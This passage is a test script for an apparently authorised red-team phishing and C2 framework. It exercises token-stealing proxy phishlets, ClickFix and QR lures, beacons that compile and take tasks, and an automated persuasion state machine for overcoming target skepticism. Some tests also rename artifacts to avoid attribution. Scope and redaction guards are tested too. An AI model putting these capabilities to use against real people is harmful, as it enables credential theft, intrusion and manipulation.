            check("oauth callback route redeems consent", _st == 200 and _cb_row["status"] == "complete"
                  and _cb_row["access_token"] == "at-consent", f"(status={_st})")
        finally:
            _cb.server.stop()

        # Refresh path against fake IdP
        from segf.identity.providers import exchange_refresh
        _ref = exchange_refresh(_prov, "fake-client", "rt-fake")
        check("refresh exchange rotates tokens", _ref["access_token"] == "at-fake-2")
    finally:
        _fake_srv.shutdown()

    # 18b. Phishlets, egress templating, domain age, report redaction
    from segf.aitm.phishlets import load_phishlet as _load_pl
    from segf.aitm.proxy import Proxy as _PX18, ProxyConfig as _PC18
    _pl = _load_pl("microsoft")
    _vars18 = {"pub_origin": "https://login.example.com", "pub_host": "login.example.com",
               "up_origin": "https://login.microsoftonline.com", "up_host": "login.microsoftonline.com",
               "pub_origin_escaped": "https:\\/\\/login.example.com"}
    _pl_out = _pl.apply_text('{"u":"https:\\/\\/login.microsoftonline.com\\/common"}',
                             "login.microsoftonline.com", _vars18)
    check("phishlet sub-filter rewrites escaped origin", "login.example.com" in _pl_out
          and "microsoftonline" not in _pl_out)
    _pl_toks = _pl.extract(body=b'{"accessToken":"tok123"}',
                           set_cookie_text="ESTSAUTH=abc123; Path=/", cookie_text="",
                           up_host="login.microsoftonline.com")
    check("phishlet extracts cookie + body tokens",
          _pl_toks.get("ESTSAUTH") == "abc123" and _pl_toks.get("access_token_body") == "tok123")
    _px18 = _PX18(_PC18(upstream="https://login.microsoftonline.com",
                        public_base="https://login.example.com", phishlet=_pl,
                        behind_proxy=True), store)
    _rew18 = _px18._rewrite_body(b'{"h":"login.microsoftonline.com","v":1}',
                                 [("Content-Type", "application/json")])
    check("proxy applies phishlet in body rewrite", b"login.example.com" in _rew18)
    from segf.util import resolve_egress_proxy as _rep18
    _pmeta = {"meta": json.dumps({"geo": {"country": "us", "city": "New York"}})}
    _e1, _s1 = _rep18("http://u-country-{country}-city-{city}-session-{session}:p@gate.example:8080", _pmeta)
    _e2, _s2 = _rep18("http://u-session-{session}@gate.example:8080", None)
    check("egress proxy geo/session templating",
          "country-US" in _e1 and "city-New_York" in _e1 and len(_s1) == 10 and _s1 != _s2)
    from segf.infra.age import check_domain_age as _cda18, parse_rdap_age as _pra18, registrable_domain as _rd18
    import datetime as _dt18
    _age18 = _pra18({"events": [{"eventAction": "registration", "eventDate": "2026-12-01T00:00:00Z"}]},
                    at=_dt18.datetime(2026, 12, 10, tzinfo=_dt18.timezone.utc))
    check("rdap age parse + registrable domain",
          _age18 == 9 and _rd18("login.example.co.uk") == "example.co.uk")
    _chk18 = _cda18("login.example.com", 30, fetcher=lambda d: {
        "events": [{"eventAction": "registration", "eventDate": "2026-12-01T00:00:00Z"}]})
    check("domain age guard flags fresh domain", _chk18["ok"] is False and _chk18["age_days"] is not None)
    from segf.report.report import _redact_capture as _rc18
    _red18 = _rc18("oauth_token", {"provider": "microsoft", "access_token": "secret123",
                                   "refresh_token": "refresh456"})
    check("report redacts oauth tokens", "secret123" not in str(_red18)
          and "refresh456" not in str(_red18) and _red18.get("access_token_sha256_prefix"))

    # 18c. ClickFix + quishing lures, C# beacon, new pretexts
    from segf.lures.gen import build_clickfix as _bcf18, build_quish_html as _bqh18, build_quish_pdf as _bqp18
    _cfp = _bcf18(tmp / "cf.html", "powershell -c cradle", os_name="macos")
    _cf_text = _cfp.read_text(encoding="utf-8")
    check("clickfix lure carries command + clipboard js",
          "clipboard" in _cf_text and "powershell -c cradle" in _cf_text and "Spotlight" in _cf_text)
    _qhp = _bqh18(tmp / "q.html", "http://127.0.0.1:18099/t/abc123")
    _qh_text = _qhp.read_text(encoding="utf-8")
    check("quish html has qr svg", "<svg" in _qh_text and _qh_text.count("<rect") > 100)
    _qpp = _bqp18(tmp / "q.pdf", "http://127.0.0.1:18099/t/abc123")
    _qp_bytes = _qpp.read_bytes()
    check("quish pdf draws qr rects", _qp_bytes.startswith(b"%PDF") and _qp_bytes.count(b" re f") > 100)
    _bundle3 = build_bundle(tmp / "bundle3", stager_url="http://127.0.0.1:9/stager.ps1",
                            host="files.example", clickfix_command="cradle-cmd",
                            quish_url="http://127.0.0.1:18099/t/xyz")
    check("bundle includes clickfix + quish",
          Path(_bundle3.get("clickfix", "")).exists() and Path(_bundle3.get("quish_pdf", "")).exists())
    from segf.c2.csbeacon import compile_cs_beacon as _ccb18, find_csc as _fcsc18, write_cs_beacon as _wcb18
    _cs_path = _wcb18(tmp / "beacon.cs", "https://cdn.example.com", psk_from("cs-test-psk"))
    _cs_text = _cs_path.read_text(encoding="utf-8")
    _csc18 = _fcsc18()
    if _csc18:
        _exe18 = _ccb18(_cs_path, tmp / "beacon18.exe")
        check("c# beacon compiles with csc", _exe18.exists() and _exe18.stat().st_size > 10000)
        import subprocess as _sp18
        _cs_psk18 = psk_from("cs-e2e-psk-" + "1" * 40)
        _cs_src18 = _wcb18(tmp / "beacon_e2e.cs", "http://127.0.0.1:19556", _cs_psk18, interval=5, jitter=0.1)
        _cs_exe18 = _ccb18(_cs_src18, tmp / "beacon_e2e.exe")
        _cs_srv18 = C2(store, _cs_psk18, engagement=scope.engagement, interval=5, host="127.0.0.1", port=19556)
        _cs_srv18.start(); time.sleep(0.5)
        try:
            def _run_cs18():
                return _sp18.run([str(_cs_exe18), "--once"], capture_output=True, text=True, timeout=60)
            _known18 = {int(s["id"]) for s in store.sessions(eid)}
            _cs_sid18 = 0
            for _try18 in range(4):
                _run_cs18()
                _new18 = [int(s["id"]) for s in store.sessions(eid) if int(s["id"]) not in _known18]
                if _new18:
                    _cs_sid18 = _new18[0]
                    break
                time.sleep(0.5)
            _cs_tid18 = add_task(store, _cs_sid18, "sysinfo") if _cs_sid18 else 0
            _run_cs18(); _run_cs18()
            _cs_tasks18 = store.tasks(_cs_sid18) if _cs_sid18 else []
            _cs_ok18 = any(t["id"] == _cs_tid18 and t["status"] == "done"
                           and "host" in (t["output"] or "") for t in _cs_tasks18)
            check("c# beacon e2e (register/task/output)", _cs_ok18,
                  f"(sid={_cs_sid18} tasks={[(t['id'], t['status']) for t in _cs_tasks18]})")
        finally:
            _cs_srv18.server.stop()
    else:
        check("c# beacon compiles with csc", "__PSKHEX__" not in _cs_text, "(no csc on host, source checked)")
    check("c# beacon source substituted", "__URL__" not in _cs_text and "cdn.example.com" in _cs_text
          and "V2Encrypt" in _cs_text)
    _lib18 = Library()
    _new_ids = {"device-multifactor", "consent-grant", "clickfix-verify",
                "quishing-document", "vishing-voice-helpdesk"}
    check("new pretexts registered", _new_ids.issubset(set(_lib18.ids())))
    from segf.pretext.engine import render_email as _render_email18
    _d18 = _render_email18(_lib18, "device-multifactor", {"name": "Vic Tim", "email": "v@acme.example"},
                        token="tok18", link="http://127.0.0.1:18099/t/tok18",
                        company="Acme", sender_domain="mail.example.com",
                        extra={"user_code": "ABCD-EFGH",
                               "verification_uri": "https://microsoft.com/devicelogin"})
    check("device pretext injects real user code", "ABCD-EFGH" in _d18.text
          and "microsoft.com/devicelogin" in _d18.text)

    # 19. Production hardening (1.2.1): version sync, dispatch guards, error containment
    import tomllib as _tomllib19
    _root19 = Path(__file__).resolve().parent.parent
    _pyproj19 = _tomllib19.loads((_root19 / "pyproject.toml").read_text(encoding="utf-8"))
    import segf as _segf19
    check("package version sync", _segf19.__version__ == _pyproj19["project"]["version"],
          f"({_segf19.__version__} vs {_pyproj19['project']['version']})")

    from segf.identity.postcapture import _execute_step as _exec_step19, run_playbook as _run_pb19
    from segf.util import ScopeError as _ScopeErr19

    class _StubGmail19:
        def send_mail(self, **kw):
            self.kw = kw
            return {"sent": True}

    _stub19 = _StubGmail19()
    _exec_step19(_stub19, "send_mail", {"to": ["a@b.example"], "subject": "s",
                                       "body_text": "hi", "body_html": "<p>hi</p>"})
    check("gmail send dispatch drops html kwarg",
          "body_html" not in _stub19.kw and _stub19.kw.get("body_text") == "hi")

    _okta_row19 = dict(_dc_row)
    _okta_row19["provider"] = "okta"
    try:
        _run_pb19(store, scope, _okta_row19, {"name": "t19", "steps": [{"name": "m", "action": "me"}]},
                  authorization="SOW-2026-014", live=True)
        check("okta token rejected by playbook runner", False)
    except _ScopeErr19:
        check("okta token rejected by playbook runner", True)

    _expired19 = dict(_dc_row)
    _expired19["expires_at"] = "2020-01-01T00:00:00+00:00"
    _expired19["refresh_token"] = "rt-dead"
    _expired19["access_token"] = "at-old"
    _ref_fail19 = _run_pb19(store, scope, _expired19,
                            {"name": "t19", "steps": [{"name": "m", "action": "me"}]},
                            authorization="SOW-2026-014", live=True,
                            endpoint_base="http://127.0.0.1:9")
    check("refresh failure returns error summary", _ref_fail19.get("status") == "error"
          and "refresh" in _ref_fail19.get("detail", ""))

    from segf.identity.device import _poll_one as _poll_one19
    _bogus19 = store.add_token_record(eid, "bogus", "device_pending", status="pending",
                                      device_code="x", client_id="c")
    _bogus_res19 = _poll_one19(store, store.token_record(_bogus19),
                               client_secret="", timeout=5, endpoint_base="")
    check("poll_one contains provider errors", _bogus_res19["status"] == "error")

    _scope2_raw = json.loads((_root19 / "examples" / "scope.example.json").read_text(encoding="utf-8"))
    _scope2_raw["engagement"] = "ACME2-RT-2026-014"
    _scope2_path = tmp / "scope2.json"
    _scope2_path.write_text(json.dumps(_scope2_raw), encoding="utf-8")
    _scope2_19 = Scope.load(str(_scope2_path))
    _eid2_19 = store.create_engagement(_scope2_19)
    store.create_campaign(_eid2_19, "cb2", "it-mfa-reenroll")
    _xflow19 = create_consent_flow(
        store, eid, _prov, client_id="fake-client",
        redirect_uri="http://127.0.0.1:18105/oauth/callback",
        scopes=["openid"], campaign_id=int(_dc_camp["id"]),
        person_id=int(_person2["person_id"]), target_token=_tok_b, endpoint_base=_fake_base)
    _land2_19 = Landing(store, LandingConfig(campaign="cb2", engagement=_scope2_19.engagement,
                                             host="127.0.0.1", port=18105, idp_base=_fake_base))
    _land2_19.start(); time.sleep(0.4)
    try:
        _st19, _body19 = http_get(f"http://127.0.0.1:18105/oauth/callback?code=good-code&state={_xflow19['state']}")
        _xrow19 = store.token_record(int(_xflow19["flow_id"]))
        check("oauth callback rejects cross-engagement state",
              "could not be completed" in _body19 and _xrow19["status"] == "pending")
    finally:
        _land2_19.server.stop()

    # 20. Audit hardening (1.2.1 P1/P2): redaction, scope/window, egress, lures, certs
    from segf.report.report import _redact_capture as _rc20
    _r1_20 = _rc20("session_replay", {"ok": True, "status": 200,
                                     "final_url": "https://idp.example/auth?code=SECRETSTATE",
                                     "cookie_names": ["ESTSAUTH"]})
    check("session_replay url query stripped", "SECRETSTATE" not in str(_r1_20)
          and _r1_20["final_url"] == "https://idp.example/auth")
    _r2_20 = _rc20("unknown_kind", {"nested": {"password": "hunter2",
                                               "link": "https://x.example/y?token=abc123"},
                                    "access_token": "tok-value-123"})
    check("unknown capture kind scrubbed fail-closed",
          "hunter2" not in str(_r2_20) and "abc123" not in str(_r2_20)
          and "tok-value-123" not in str(_r2_20) and _r2_20["nested"]["password_length"] == 7)
    _r3_20 = _rc20("device_code_issued", {"user_code": "ABCD-EFGH",
                                          "verification_uri": "https://microsoft.com/devicelogin?user_code=ABCD-EFGH"})
    check("device_code_issued strips code from uri", "ABCD-EFGH" not in str(_r3_20))

    from segf.infra.age import check_domain_age as _cda20
    _age20 = _cda20("login.freshage20.example", 14, fetcher=lambda d: {})
    check("domain age fails closed on unknown", _age20["ok"] is False and _age20["age_days"] is None)
    import segf.infra.age as _age_mod20
    from segf.phish.sender import _check_infra_age as _check_age20
    _orig_cda20 = _age_mod20.check_domain_age
    _age_mod20.check_domain_age = lambda dom, min_days, fetcher=None: {  # type: ignore[assignment]
        "domain": dom, "age_days": None, "min_age_days": min_days, "ok": False}
    _saved_min20 = scope.min_infra_age_days
    scope.min_infra_age_days = 14
    try:
        _check_age20(scope, ["login.example.com"])
        check("sender age gate fails closed", False)
    except Exception:
        check("sender age gate fails closed", True)
    finally:
        scope.min_infra_age_days = _saved_min20
        _age_mod20.check_domain_age = _orig_cda20

    store.create_campaign(_eid2_19, "mfa-wave-1", "it-mfa-reenroll")
    try:
        Landing(store, LandingConfig(campaign="mfa-wave-1", host="127.0.0.1", port=18107))
        check("ambiguous campaign name refused", False)
    except SystemExit:
        check("ambiguous campaign name refused", True)

    _scope3_raw = json.loads((_root19 / "examples" / "scope.example.json").read_text(encoding="utf-8"))
    _scope3_raw["engagement"] = "PAST-RT-2020-001"
    _scope3_raw["window"] = {"start": "2020-01-01T00:00:00+00:00", "end": "2020-01-31T18:00:00+00:00"}
    _scope3_path = tmp / "scope3.json"
    _scope3_path.write_text(json.dumps(_scope3_raw), encoding="utf-8")
    _eid3_20 = store.create_engagement(Scope.load(str(_scope3_path)))
    _pid3_20 = store.upsert_person(_eid3_20, "past@acme.example", name="Past Vic")
    _cid3_20 = store.create_campaign(_eid3_20, "past1", "it-mfa-reenroll")
    _tok3_20 = store.add_target(_cid3_20, _pid3_20)
    _past_land20 = Landing(store, LandingConfig(campaign="past1", engagement="PAST-RT-2020-001",
                                                host="127.0.0.1", port=18106))
    _past_land20.start(); time.sleep(0.4)
    try:
        _st20, _body20 = http_post(f"http://127.0.0.1:18106/login?t={_tok3_20}",
                                   {"t": _tok3_20, "login": "past@acme.example", "password": "Whatever1!"})
        _caps3_20 = store.captures(_cid3_20)
        check("landing refuses capture outside window",
              not any(c["kind"] == "credentials" for c in _caps3_20))
    finally:
        _past_land20.server.stop()

    from segf.aitm.proxy import Proxy as _Proxy20, ProxyConfig as _PCfg20
    try:
        _Proxy20(_PCfg20(upstream="https://evil.example.org", public_base="http://127.0.0.1:18444",
                         engagement=scope.engagement, behind_proxy=True), store)
        check("proxy refuses out-of-scope upstream", False)
    except ValueError:
        check("proxy refuses out-of-scope upstream", True)
    _px20 = _Proxy20(_PCfg20(upstream="http://127.0.0.1:18080", public_base="http://login.example.com",
                             behind_proxy=True,
                             host_map={"login.example.com": "http://127.0.0.1:18080"}), store)
    check("proxy refuses unknown mapped host", _px20._ctx_for({"host": "unknown.example.com"}) is None)
    _px20.jars["k1"] = {"session": "abc"}
    _rep20 = _px20.replay("k1", url="https://evil.example.org/steal")
    check("replay refuses non-upstream target", _rep20["ok"] is False
          and "configured upstream" in _rep20["reason"])
    _px20b = _Proxy20(_PCfg20(upstream="http://127.0.0.1:18080", public_base="http://127.0.0.1:18445",
                              behind_proxy=True, egress_proxy="https://u:p@gate.example:8443"), store)
    check("egress scheme preserved", _px20b._egress_parts()[0] == "https")

    from segf.aitm.phishlets import Phishlet as _Phishlet20, load_phishlet as _load_pl20
    _okta20 = _load_pl20("okta")
    _sid20 = _okta20.extract(body=b"", set_cookie_text="a=1\nsid=xyz789; Path=/",
                             cookie_text="", up_host="acme.okta.com")
    check("phishlet extracts later set-cookie lines", _sid20.get("sid") == "xyz789")
    try:
        _Phishlet20.from_dict({"name": "x", "extractors": [{"name": "a", "source": "bogus", "pattern": "x"}]})
        check("phishlet schema validation", False)
    except ValueError:
        check("phishlet schema validation", True)

    from segf.aitm.proxy import ensure_cert as _ensure20
    try:
        _ensure20("../../evil.com", str(tmp / "certx"))
        check("ensure_cert rejects traversal host", False)
    except ValueError:
        check("ensure_cert rejects traversal host", True)
    _c20a, _k20a = _ensure20("login.example.com", str(tmp / "certx"))
    Path(_c20a).write_text("garbage")
    _c20b, _k20b = _ensure20("login.example.com", str(tmp / "certx"))
    check("ensure_cert regenerates corrupt pair", Path(_c20b).read_bytes().startswith(b"-----BEGIN CERTIFICATE-----"))

    from segf.c2.csbeacon import render_cs_beacon as _render_cs20
    _cs20 = _render_cs20("https://cdn.example.com/__INTERVAL__", psk_from("render-test"))
    check("cs render is single-pass", "__INTERVAL__" in _cs20 and "Interval = 60" in _cs20)
    try:
        _render_cs20("https://cdn.example.com", psk_from("render-test"), interval=float("nan"))
        check("cs render rejects nan interval", False)
    except ValueError:
        check("cs render rejects nan interval", True)
    _csq20 = _render_cs20('https://cdn.example.com/a"b', psk_from("render-test"))
    check("cs render escapes quotes in url", '\\"' in _csq20)

    from segf.lures.gen import build_bundle as _bundle20, build_clickfix as _bcf20
    _cf20 = _bcf20(tmp / "cf20.html", "x</script><script>alert(1)</script>")
    check("clickfix js string cannot break out", "</script><script>alert(1)" not in _cf20.read_text(encoding="utf-8"))
    try:
        _bundle20(tmp / "bundle20", stager_url="http://127.0.0.1:9/s.ps1", host="files.example",
                  beacon_psk="")
        check("bundle rejects empty beacon psk", False)
    except ValueError:
        check("bundle rejects empty beacon psk", True)

    _px20c = _Proxy20(_PCfg20(upstream="https://login.acme.example", public_base="http://127.0.0.1:18446",
                              behind_proxy=True, campaign="mfa-wave-1", engagement=scope.engagement), store)
    _px20c._capture_set_cookies(_tok_a, [("Set-Cookie", "session=abc123; Path=/")], "/")
    _px20c._capture_set_cookies(_tok_a, [("Set-Cookie", "session=; Max-Age=0")], "/")
    _caps20 = [json.loads(c["data"] or "{}") for c in store.captures(int(_dc_camp["id"]))
               if c["kind"] == "aitm_cookies" and c.get("token") == _tok_a]
    check("cookie deletion tombstone persisted",
          bool(_caps20) and _caps20[-1].get("jar_cleared") is True and _caps20[-1].get("cookies") == {})

    # 21. Autonomous operations (1.3): FSM, classifier, critic, memory, closed loop
    from segf.autonomy.classifier import classify as _classify21
    from segf.autonomy.critic import audit as _critic21
    from segf.autonomy.fsm import Evidence as _Ev21, evaluate as _eval21
    _tr21 = _eval21("RECON", _Ev21(touches_sent=1))
    check("fsm recon->rapport on primer", _tr21 is not None and _tr21.to_state == "RAPPORT")
    _tr21b = _eval21("REQUEST", _Ev21(compliance=0.9, skepticism=0.8, last_intent="verification_question"))
    check("fsm request->deferral on skepticism", _tr21b is not None and _tr21b.to_state == "VERIFICATION_BYPASS")
    _tr21c = _eval21("REQUEST", _Ev21(compliance=0.9, skepticism=0.8, last_intent="hostile"))
    check("fsm abort dominates", _tr21c is not None and _tr21c.to_state == "ABORT")
    _cl21 = _classify21("Who are you exactly? Please verify your identity and send that from a corporate address.")
    check("classifier verification intent", _cl21.intent == "verification_question" and _cl21.skepticism >= 0.6)
    _cl21b = _classify21("This is a scam, I am reporting you and blocking this number.")
    check("classifier hostile intent", _cl21b.intent == "hostile")
    _cl21c = _classify21("Sounds good, thank you — go ahead please.")
    check("classifier compliance intent", _cl21c.intent == "compliance_signal" and _cl21c.compliance_delta > 0.2)
    _v21 = _critic21(subject="hello", body="This is a red team phishing simulation, ack the SOW-2026-001")
    check("critic blocks opsec leaks", _v21.status == "block")
    _v21b = _critic21(subject="Update", body="The total is $48,200 for the migration.",
                      facts={}, person_name="Vic Tim", org_name="Acme")
    check("critic flags uncommitted amounts", _v21b.status == "warn"
          and any("$48,200" in f for f in _v21b.findings))
    _v21c = _critic21(subject="Update", body="The total is $48,200 for the migration.",
                      facts={"amount": "$48,200"}, person_name="Vic Tim", org_name="Acme")
    check("critic passes committed claims", _v21c.status == "pass")

    from segf.autonomy.channels import SimulatorDriver as _Sim21
    from segf.autonomy.memory import record_claims as _rec21
    from segf.autonomy.orchestrator import Orchestrator as _Orch21, OrchestratorConfig as _OCfg21
    _scope21 = Scope.load(str(_root19 / "examples" / "scope.example.json"))
    _scope21.send_hours = {"start": "00:00", "end": "23:59", "tz_offset": 0}
    _auto_cid21 = store.create_campaign(eid, "auto21", "it-mfa-reenroll")
    _auto_pid21 = store.upsert_person(eid, "auto@acme.example", name="Auto Vic")
    _sim21 = _Sim21([
        {"text": "Thanks for the heads up, sounds good."},
        {"text": "Yes please, go ahead and send it over."},
        {"text": "Perfect, thank you — go ahead."},
    ])
    _orch21 = _Orch21(store, _scope21, {"email": _sim21},
                      _OCfg21(min_interval_minutes=0, jitter_minutes=0,
                              landing_base="http://127.0.0.1:8080", sender_domain="mail.example.com"))
    _thread21 = _orch21.create_thread("auto21", "auto@acme.example", "credential",
                                      context_hint="vendor migration to the new portal")
    _conf21a = _rec21(store, int(_thread21["id"]), eid, {"ticket": "INC-1001"}, source="test")
    _conf21b = _rec21(store, int(_thread21["id"]), eid, {"ticket": "INC-2002"}, source="test")
    check("claim ledger detects contradictions", bool(_conf21b) and _conf21b[0]["key"] == "ticket")
    for _i21 in range(6):
        _orch21.run(max_cycles=1, interval_seconds=0)
        if store.thread(int(_thread21["id"]))["status"] == "completed":
            break
    _frow21 = store.thread(int(_thread21["id"]))
    _ftouches21 = store.touches(int(_thread21["id"]))
    check("autonomy loop reaches handoff",
          _frow21["status"] == "completed" and _frow21["state"] == "HANDOFF"
          and any(t["step"] == "handoff" and t["status"] == "sent" and "/t/" in (t["body"] or "")
                  for t in _ftouches21),
          f"(state={_frow21['state']} status={_frow21['status']})")
    _thread21b = _orch21.create_thread("auto21", "auto@acme.example", "credential",
                                       context_hint="red team phishing simulation SOW-2026-001")
    _btouches21 = store.touches(int(_thread21b["id"]))
    check("critic blocks tainted primer touch",
          any(t["status"] == "blocked" for t in _btouches21))
    _thread21c = _orch21.create_thread("auto21", "auto@acme.example", "credential",
                                       context_hint="quarterly vendor review")
    _orch21.inject(int(_thread21c["id"]), "This sounds like a scam. Stop contacting me, I am reporting you.")
    _aborted21 = store.thread(int(_thread21c["id"]))
    check("hostile reply aborts thread", _aborted21["state"] == "ABORT" and _aborted21["status"] == "aborted")
    for _b21 in range(3):
        store.add_autonomy_event(eid, "bounce_hard", thread_id=int(_thread21b["id"]),
                                 payload={"detail": "550 mailbox unavailable"})
    _wd21 = _orch21.watchdog()
    check("watchdog throttles on bounce spike",
          any("throttled" in a for a in _wd21["actions"]))

    # 22. OSINT ingestion + trust-graph suggestions (monkeypatched collectors, loopback store)
    import contextlib as _ctxlib22
    import io as _io22
    import types as _types22
    import segf.recon.collect as _collect22
    _orig_dns22 = _collect22.dns_inventory
    _orig_crt22 = _collect22.subdomains_crtsh
    _orig_gh22 = _collect22.github_commit_emails
    _collect22.dns_inventory = lambda d, s: {"mx": [{"exchange": "mx.acme.example"}], "spf": ["v=spf1 -all"]}  # type: ignore[assignment]
    _collect22.subdomains_crtsh = lambda d, s: ["a.acme.example", "b.acme.example"]  # type: ignore[assignment]
    _collect22.github_commit_emails = lambda org, repo, token=None: [  # type: ignore[assignment]
        {"email": "gh@acme.example", "name": "GH User"}, {"email": "gh@acme.example", "name": "GH User"}]
    try:
        from segf.cli import cmd_autonomy_ingest_osint as _ingest22, cmd_autonomy_suggest as _suggest22

        class _Cap22:
            def __init__(self):
                self.buffer = _io22.BytesIO()

            def write(self, _s):
                pass

            def flush(self):
                pass

        _ns22 = _types22.SimpleNamespace(scope=str(_root19 / "examples" / "scope.example.json"),
                                         db=str(store.path), domain="acme.example",
                                         github_org="acme", github_repo="", scrape_url="", max_pages=12)
        _cap22 = _Cap22()
        with _ctxlib22.redirect_stdout(_cap22):
            _rc22 = _ingest22(_ns22)
        _sum22 = json.loads(_cap22.buffer.getvalue().decode("utf-8"))
        check("osint ingest resolves entities",
              _rc22 == 0 and _sum22["sources"]["crtsh_subdomains"] == 2
              and store.person_by_email(eid, "gh@acme.example") is not None)
        _cap22b = _Cap22()
        with _ctxlib22.redirect_stdout(_cap22b):
            _rc22b = _suggest22(_types22.SimpleNamespace(
                scope=str(_root19 / "examples" / "scope.example.json"), db=str(store.path), top=5))
        _sug22 = json.loads(_cap22b.buffer.getvalue().decode("utf-8"))
        check("trust-graph suggestions render",
              _rc22b == 0 and isinstance(_sug22.get("entry_points"), list) and len(_sug22["entry_points"]) >= 1)
    finally:
        _collect22.dns_inventory = _orig_dns22  # type: ignore[assignment]
        _collect22.subdomains_crtsh = _orig_crt22  # type: ignore[assignment]
        _collect22.github_commit_emails = _orig_gh22  # type: ignore[assignment]

    # 23. Identity-leak hardening (1.3.1): cookies, task names, selectors, HELO, recon egress
    from segf.aitm.proxy import Proxy as _Proxy23
    _stripped23 = _Proxy23._strip_binding_cookie("vid=tok123; session=xyz; ESTSAUTH=q")
    check("binding cookie stripped before upstream", _stripped23 == "session=xyz; ESTSAUTH=q")
    _land23 = Landing(store, LandingConfig(campaign="mfa-wave-1", engagement=scope.engagement,
                                           host="127.0.0.1", port=18108))
    _land23.start(); time.sleep(0.4)
    try:
        import socket as _sock23
        _s23 = _sock23.create_connection(("127.0.0.1", 18108), timeout=5)
        _s23.settimeout(2)
        _s23.sendall(b"GET /health HTTP/1.0\r\nHost: 127.0.0.1\r\n\r\n")
        _resp23 = b""
        try:
            while True:
                _chunk23 = _s23.recv(4096)
                if not _chunk23:
                    break
                _resp23 += _chunk23
        except (TimeoutError, _sock23.timeout):
            pass
        _s23.close()
        check("http server header carries no python version",
              b"Python" not in _resp23 and b"Server:" in _resp23)
        _st23, _body23 = http_get(f"http://127.0.0.1:18108/t/{_tok_a}")
        check("landing cookie renamed neutrally", _st23 in (200, 302))
    finally:
        _land23.server.stop()
    check("landing cookie name has no framework brand",
          "segf_t" not in (_land23._token_cookie("abc") or "") and _land23._token_cookie("abc").startswith("vt="))
    from segf.c2.psbeacon import ps_beacon_script as _ps_script23
    _ps_text23 = _ps_script23("https://cdn.example.com", psk_from("ident-test-psk"))
    check("ps beacon persistence renamed", "SEFBeacon" not in _ps_text23 and "SessionSync" in _ps_text23)
    _cs_text23 = _render_cs20("https://cdn.example.com", psk_from("ident-test-psk"))
    check("cs beacon identity renamed", "SegfBeacon" not in _cs_text23 and "SEFBeacon" not in _cs_text23
          and "session_sync.json" in _cs_text23)
    import inspect as _inspect23
    from segf.infra.provision import make_plan as _make_plan23
    check("default dkim selector neutral", _inspect23.signature(_make_plan23).parameters["selector"].default == "s1")
    _smtp_text23 = Path(_root19 / "segf" / "net" / "smtp.py").read_text(encoding="utf-8")
    check("smtp helo never leaks hostname", "getfqdn" not in _smtp_text23)
    _orig_req_get23 = _collect22.requests.get
    _captured23: dict = {}

    def _fake_get23(url, **kw):
        _captured23.update(kw)
        return _types22.SimpleNamespace(status_code=200, headers={})

    _collect22.requests.get = _fake_get23  # type: ignore[assignment]
    _saved_egress23 = os.environ.get("SEGF_EGRESS_PROXY", "")
    os.environ["SEGF_EGRESS_PROXY"] = "http://127.0.0.1:18089"
    try:
        _collect22._http("http://127.0.0.1:9/x")
        check("recon http honours egress proxy env",
              bool(_captured23.get("proxies")) and "18089" in str(_captured23["proxies"]))
    finally:
        _collect22.requests.get = _orig_req_get23  # type: ignore[assignment]
        if _saved_egress23:
            os.environ["SEGF_EGRESS_PROXY"] = _saved_egress23
        else:
            os.environ.pop("SEGF_EGRESS_PROXY", None)

    print()
    if FAILURES:
        print(f"FAILED ({len(FAILURES)}): {', '.join(FAILURES)}")
        return 1
    print("ALL CHECKS PASSED")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
